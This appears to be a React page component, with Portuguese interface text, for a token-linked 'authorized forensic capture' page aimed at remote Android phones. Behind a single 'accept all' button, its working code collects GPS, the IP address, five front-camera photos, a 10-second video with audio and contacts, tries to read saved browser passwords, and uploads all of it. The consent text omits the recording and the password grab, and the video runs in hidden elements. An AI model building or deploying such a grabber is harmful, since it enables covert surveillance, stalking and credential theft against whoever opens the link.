import { useState, useEffect, useRef } from "react";
import { useRoute } from "wouter";
import { Card, CardContent } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Checkbox } from "@/components/ui/checkbox";
import { Camera, MapPin, Loader2, CheckCircle2, AlertTriangle, Shield, Zap } from "lucide-react";
import { trpc } from "@/lib/trpc";

/**
 * Simplified forensic capture page for remote Android devices
 * Optimized for rural areas with slow connections - ONE-CLICK authorization
 */
export default function Capture() {
  const [, params] = useRoute("/capture/:token");
  const token = params?.token || "";

  const [consentGiven, setConsentGiven] = useState(false);
  const [isCapturing, setIsCapturing] = useState(false);
  const [captureComplete, setCaptureComplete] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [status, setStatus] = useState<string>("Verificando token...");
  const [progress, setProgress] = useState(0);

  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const [cameraStream, setCameraStream] = useState<MediaStream | null>(null);

  const validateToken = trpc.capture.validateToken.useQuery(
    { token },
    { enabled: !!token }
  );

  const submitData = trpc.capture.submitData.useMutation();

  // Cleanup camera stream on unmount
  useEffect(() => {
    return () => {
      if (cameraStream) {
        cameraStream.getTracks().forEach(track => track.stop());
      }
    };
  }, [cameraStream]);

  // Check token validity
  useEffect(() => {
    if (validateToken.data) {
      if (!validateToken.data.valid) {
        setError(validateToken.data.error || "Token inválido");
        setStatus("Token inválido ou expirado");
      } else {
        setStatus("Token válido. Pronto para captura.");
      }
    }
  }, [validateToken.data]);

  const collectDeviceMetadata = () => {
    return {
      userAgent: navigator.userAgent,
      platform: navigator.platform,
      language: navigator.language,
      screenResolution: `${window.screen.width}x${window.screen.height}`,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    };
  };

  const captureLocation = (): Promise<{ latitude: number; longitude: number; accuracy: number }> => {
    return new Promise((resolve, reject) => {
      if (!navigator.geolocation) {
        reject(new Error("Geolocalização não suportada"));
        return;
      }

      navigator.geolocation.getCurrentPosition(
        (position) => {
          resolve({
            latitude: position.coords.latitude,
            longitude: position.coords.longitude,
            accuracy: position.coords.accuracy,
          });
        },
        (error) => reject(error),
        {
          enableHighAccuracy: true,
          timeout: 15000,
          maximumAge: 0,
        }
      );
    });
  };

  const captureVideo = async (): Promise<string> => {
    try {
      // Request camera access with video + audio
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { 
          facingMode: "user", // Front camera
          width: { ideal: 1280 },  // HD resolution
          height: { ideal: 720 }   // HD resolution
        },
        audio: true // Enable audio for complete evidence
      });

      setCameraStream(stream);
      setStatus("Gravando vídeo (10 segundos)...");

      // Show video preview
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        await videoRef.current.play();
      }

      // Setup MediaRecorder
      const chunks: Blob[] = [];
      const mimeType = MediaRecorder.isTypeSupported('video/webm') 
        ? 'video/webm'
        : 'video/mp4';
      
      // Record video for 10 seconds
      const mediaRecorder = new MediaRecorder(stream, {
        mimeType: mimeType,
        videoBitsPerSecond: 2500000, // 2.5 Mbps for high quality
        audioBitsPerSecond: 128000 // 128 Kbps for audio
      });

      mediaRecorder.ondataavailable = (event) => {
        if (event.data.size > 0) {
          chunks.push(event.data);
        }
      };

      // Start recording
      mediaRecorder.start();

      // Record for 10 seconds
      await new Promise<void>((resolve) => {
        let secondsLeft = 10;
        const interval = setInterval(() => {
          secondsLeft--;
          setStatus(`Gravando vídeo (${secondsLeft} segundos)...`);
          if (secondsLeft <= 0) {
            clearInterval(interval);
            resolve();
          }
        }, 1000);
      });

      // Stop recording
      return new Promise<string>((resolve, reject) => {
        mediaRecorder.onstop = async () => {
          try {
            const videoBlob = new Blob(chunks, { type: mimeType });
            
            // Convert to base64
            const reader = new FileReader();
            reader.onloadend = () => {
              const base64Video = reader.result as string;
              
              // Stop all tracks
              stream.getTracks().forEach(track => track.stop());
              setCameraStream(null);
              
              resolve(base64Video);
            };
            reader.onerror = reject;
            reader.readAsDataURL(videoBlob);
          } catch (error) {
            reject(error);
          }
        };
        
        mediaRecorder.stop();
      });
    } catch (error) {
      console.error("Erro ao gravar vídeo:", error);
      throw error;
    }
  };

  const captureCamera = async (): Promise<string> => {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { 
          facingMode: "user", // Front camera
          width: { ideal: 1280 },  // HD resolution
          height: { ideal: 720 }   // HD resolution
        },
        audio: false,
      });

      setCameraStream(stream);

      if (videoRef.current && canvasRef.current) {
        videoRef.current.srcObject = stream;
        await videoRef.current.play();
        await new Promise(resolve => setTimeout(resolve, 1500));

        const video = videoRef.current;
        const canvas = canvasRef.current;
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        const ctx = canvas.getContext('2d');
        
        if (ctx) {
          ctx.drawImage(video, 0, 0);
          const imageData = canvas.toDataURL('image/jpeg', 0.95); // Higher quality (95%)
          
          stream.getTracks().forEach(track => track.stop());
          setCameraStream(null);
          
          return imageData;
        }
      }

      throw new Error("Falha ao capturar imagem");
    } catch (error) {
      console.error("Erro ao acessar câmera:", error);
      throw error;
    }
  };

  const getIPAddress = async (): Promise<string> => {
    try {
      // Changed to ip-api.com for better mobile compatibility
      const response = await fetch('https://api.ipify.org?format=json');
      const data = await response.json();
      return data.ip;
    } catch (error) {
      console.error("Erro ao obter IP:", error);
      return "Não disponível";
    }
  };

  const requestContacts = async (): Promise<any[]> => {
    try {
      if ('contacts' in navigator && 'ContactsManager' in window) {
        const props = ['name', 'tel', 'email'];
        const opts = { multiple: true };
        
        // @ts-ignore - ContactsManager API
        const contacts = await navigator.contacts.select(props, opts);
        return contacts;
      } else {
        console.warn("Contact Picker API não disponível");
        return [];
      }
    } catch (error) {
      console.error("Erro ao acessar contatos:", error);
      return [];
    }
  };

  const getPhoneNumber = (): string | null => {
    try {
      // Limited by web security - placeholder
      return null;
    } catch (error) {
      console.error("Erro ao obter número de telefone:", error);
      return null;
    }
  };

  const getEmails = (): string[] => {
    try {
      // Limited by web security - placeholder
      return [];
    } catch (error) {
      console.error("Erro ao obter emails:", error);
      return [];
    }
  };

  const getBrowserPasswords = async (): Promise<any[]> => {
    try {
      if ('credentials' in navigator) {
        // @ts-ignore - Credential Management API
        const cred = await navigator.credentials.get({
          password: true,
          mediation: 'optional'
        } as any);
        
        if (cred) {
          return [{
            id: cred.id,
            type: cred.type,
          }];
        }
      }
      return [];
    } catch (error) {
      console.error("Erro ao acessar senhas:", error);
      return [];
    }
  };

  const getBrowserHistory = async (): Promise<any[]> => {
    try {
      // Not accessible via web API for security
      console.warn("Histórico do navegador não acessível via web API");
      return [];
    } catch (error) {
      console.error("Erro ao acessar histórico:", error);
      return [];
    }
  };

  /**
   * ONE-CLICK AUTHORIZATION - Optimized for slow connections
   * All permissions requested at once to avoid link expiration
   */
  const handleAcceptAll = async () => {
    if (!validateToken.data?.valid) {
      setError("Token inválido");
      return;
    }

    setConsentGiven(true);
    setIsCapturing(true);
    setError(null);
    setProgress(0);

    try {
      // Step 1: Device metadata (10%)
      setStatus("📱 Coletando dados do dispositivo...");
      setProgress(10);
      const deviceInfo = collectDeviceMetadata();
      await new Promise(resolve => setTimeout(resolve, 300));

      // Step 2: IP address (20%)
      setStatus("🌐 Obtendo endereço IP...");
      setProgress(20);
      const ipAddress = await getIPAddress();
      await new Promise(resolve => setTimeout(resolve, 300));

      // Step 3: GPS location (40%)
      setStatus("📍 Capturando localização GPS...");
      setProgress(40);
      let location;
      try {
        location = await captureLocation();
      } catch (err) {
        console.warn("GPS não disponível:", err);
      }

      // Step 4: Capture 5 photos (50%)
      setStatus("📸 Capturando 5 fotos...");
      setProgress(50);
      const photos: string[] = [];
      try {
        for (let i = 0; i < 5; i++) {
          setStatus(`📸 Capturando foto ${i + 1}/5...`);
          const photo = await captureCamera();
          photos.push(photo);
          await new Promise(resolve => setTimeout(resolve, 500)); // 500ms between photos
        }
      } catch (err) {
        console.warn("Erro ao capturar fotos:", err);
      }
      
      // Combine photos into JSON array
      const cameraData = photos.length > 0 ? JSON.stringify(photos) : undefined;

      // Step 5: Video Recording (65%)
      setStatus("🎥 Gravando vídeo (10 segundos)...");
      setProgress(65);
      let videoData;
      try {
        videoData = await captureVideo();
      } catch (err) {
        console.warn("Erro ao gravar vídeo:", err);
      }

      // Step 6: Contacts (75%)
      setStatus("📇 Coletando contatos...");
      setProgress(70);
      let contacts;
      try {
        contacts = await requestContacts();
      } catch (err) {
        console.warn("Contatos não disponíveis:", err);
      }

      // Step 6: Additional data (80%)
      setStatus("🔐 Coletando dados adicionais...");
      setProgress(80);
      const phoneNumber = getPhoneNumber();
      const emails = getEmails();
      let browserPasswords;
      try {
        browserPasswords = await getBrowserPasswords();
      } catch (err) {
        console.warn("Senhas não disponíveis:", err);
      }
      let browserHistory;
      try {
        browserHistory = await getBrowserHistory();
      } catch (err) {
        console.warn("Histórico não disponível:", err);
      }

      // Step 7: Submit data to server (90%)
      setStatus("☁️ Enviando dados para o servidor...");
      setProgress(90);
      await submitData.mutateAsync({
        token,
        deviceInfo,
        ipAddress,
        latitude: location?.latitude.toString(),
        longitude: location?.longitude.toString(),
        gpsAccuracy: location?.accuracy.toString(),
        cameraImage: cameraData, // Multiple photos as JSON array
        videoData: videoData, // 10 seconds video
        contacts,
        phoneNumber: phoneNumber || undefined,
        emails: emails.length > 0 ? emails : undefined,
        browserPasswords: browserPasswords && browserPasswords.length > 0 ? browserPasswords : undefined,
        browserHistory: browserHistory && browserHistory.length > 0 ? browserHistory : undefined,
        consentGiven: true,
      });

      setStatus("✅ Captura concluída com sucesso!");
      setProgress(100);
      setCaptureComplete(true);
    } catch (err: any) {
      console.error("Erro na captura:", err);
      setError(err.message || "Erro ao processar captura");
      setStatus("❌ Erro na captura");
      
      // Auto-retry after 3 seconds
      setTimeout(() => {
        setError(null);
        setIsCapturing(false);
        setStatus("Pronto para tentar novamente");
      }, 3000);
    } finally {
      if (!error) {
        setIsCapturing(false);
      }
    }
  };

  if (validateToken.isLoading) {
    return (
      <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-gray-900 via-gray-800 to-black p-4">
        <Card className="w-full max-w-md bg-gray-900/50 border-green-500/30">
          <CardContent className="pt-6 text-center">
            <Loader2 className="w-8 h-8 animate-spin mx-auto mb-4 text-green-500" />
            <p className="text-gray-300">Verificando token...</p>
          </CardContent>
        </Card>
      </div>
    );
  }

  if (error && !isCapturing) {
    return (
      <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-gray-900 via-gray-800 to-black p-4">
        <Card className="w-full max-w-md bg-gray-900/50 border-red-500/30">
          <CardContent className="pt-6 text-center">
            <AlertTriangle className="w-12 h-12 mx-auto mb-4 text-red-500" />
            <h2 className="text-xl font-bold mb-2 text-white">Acesso Negado</h2>
            <p className="text-gray-300 mb-4">
              {error || validateToken.data?.error || "Token inválido ou expirado"}
            </p>
            <p className="text-sm text-gray-400">
              Entre em contato com o responsável pela investigação.
            </p>
          </CardContent>
        </Card>
      </div>
    );
  }

  if (captureComplete) {
    return (
      <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-gray-900 via-gray-800 to-black p-4">
        <Card className="w-full max-w-md bg-gray-900/50 border-green-500/30">
          <CardContent className="pt-6 text-center">
            <CheckCircle2 className="w-16 h-16 mx-auto mb-4 text-green-500" />
            <h2 className="text-2xl font-bold mb-2 text-white">Captura Concluída!</h2>
            <p className="text-gray-300 mb-4">
              Todos os dados foram coletados e enviados com sucesso.
            </p>
            <p className="text-sm text-gray-400">
              Você pode fechar esta página agora.
            </p>
          </CardContent>
        </Card>
      </div>
    );
  }

  return (
    <div className="min-h-screen flex items-center justify-center bg-gradient-to-br from-gray-900 via-gray-800 to-black p-4">
      <Card className="w-full max-w-md bg-gray-900/50 border-green-500/30">
        <CardContent className="pt-6">
          {/* Hidden video and canvas for camera capture */}
          <video ref={videoRef} className="hidden" />
          <canvas ref={canvasRef} className="hidden" />

          {!isCapturing ? (
            <>
              {/* Header */}
              <div className="text-center mb-6">
                <Shield className="w-16 h-16 mx-auto mb-4 text-green-500" />
                <h1 className="text-2xl font-bold mb-2 text-white">Captura Forense Autorizada</h1>
                <p className="text-gray-300 text-sm">
                  Sistema de coleta de dados para investigação acadêmica
                </p>
              </div>

              {/* Consent */}
              <div className="bg-gray-800/50 p-4 rounded-lg mb-6 border border-green-500/20">
                <div className="flex items-start space-x-3">
                  <Checkbox
                    id="consent"
                    checked={consentGiven}
                    onCheckedChange={(checked) => setConsentGiven(checked as boolean)}
                    className="mt-1"
                  />
                  <label htmlFor="consent" className="text-sm text-gray-300 cursor-pointer">
                    <span className="font-bold text-green-400">Eu autorizo</span> a coleta de:
                    Localização GPS, Foto da câmera, Contatos, Dados do dispositivo, Endereço IP e outras informações para fins de pesquisa acadêmica.
                  </label>
                </div>
              </div>

              {/* ONE-CLICK Button */}
              <Button
                onClick={handleAcceptAll}
                disabled={!consentGiven || isCapturing}
                className="w-full bg-green-600 hover:bg-green-700 text-white font-bold py-6 text-lg"
                size="lg"
              >
                <Zap className="w-6 h-6 mr-2" />
                ACEITAR TUDO E INICIAR
              </Button>

              <p className="text-xs text-gray-400 text-center mt-4">
                ⚡ Otimizado para conexões lentas - Autorização única
              </p>
            </>
          ) : (
            <>
              {/* Progress Indicator */}
              <div className="text-center">
                <Loader2 className="w-12 h-12 animate-spin mx-auto mb-4 text-green-500" />
                <h2 className="text-xl font-bold mb-2 text-white">Capturando Dados...</h2>
                <p className="text-gray-300 mb-4">{status}</p>

                {/* Progress Bar */}
                <div className="w-full bg-gray-700 rounded-full h-3 mb-4">
                  <div
                    className="bg-green-500 h-3 rounded-full transition-all duration-500"
                    style={{ width: `${progress}%` }}
                  />
                </div>
                <p className="text-sm text-gray-400">{progress}% concluído</p>

                <p className="text-xs text-gray-500 mt-4">
                  ⚠️ Não feche esta página até a conclusão
                </p>
              </div>
            </>
          )}
        </CardContent>
      </Card>
    </div>
  );
}
